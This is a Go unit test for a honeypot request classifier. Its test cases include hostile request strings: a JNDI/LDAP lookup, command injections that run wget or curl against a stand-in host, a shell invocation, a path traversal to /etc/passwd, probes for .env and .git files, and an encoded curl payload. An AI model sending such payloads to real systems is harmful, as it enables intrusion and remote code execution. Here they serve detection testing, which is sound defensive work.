package honeypot

import (
	"testing"

	"github.com/f-bahesna/ai-honeypot-lab/internal/events"
)

func TestClassify(t *testing.T) {
	cases := []struct {
		in, name string
		sev      events.Severity
		typ      events.Type
	}{
		{"/index.html? ", "", events.SeverityLow, events.TypeHoneypotConnection},
		{"/? Mozilla ${JNDI:ldap://203.0.113.10/a}", "jndi_lookup", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/cgi-bin/ping?ip=1.1.1.1;wget http://203.0.113.10/x.sh", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/api?q=$(curl 203.0.113.10)", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/x?cmd=/bin/sh -c id", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
		{"/static/../../etc/passwd?", "path_traversal", events.SeverityHigh, events.TypeHoneypotConnection},
		{"/.env?", "sensitive_path", events.SeverityMedium, events.TypeHoneypotConnection},
		{"/.git/config?", "sensitive_path", events.SeverityMedium, events.TypeHoneypotConnection},
		{"/WP-LOGIN.PHP?", "sensitive_path", events.SeverityMedium, events.TypeHoneypotConnection},
		// Known false negative, kept as documentation: an encoded payload
		// the rules do not decode slips through as "low".
		{"/x?c=Y3VybCBldmlsLmV4YW1wbGU=", "", events.SeverityLow, events.TypeHoneypotConnection},
		// Known false positive: a harmless search for the word "cat".
		{"/search?q=dog | cat", "command_injection", events.SeverityHigh, events.TypeHoneypotCommand},
	}
	for _, tc := range cases {
		got := Classify(tc.in)
		if got.Name != tc.name || got.Severity != tc.sev || got.Type != tc.typ {
			t.Errorf("Classify(%q) = %+v, want %s/%s/%s", tc.in, got, tc.name, tc.typ, tc.sev)
		}
	}
}
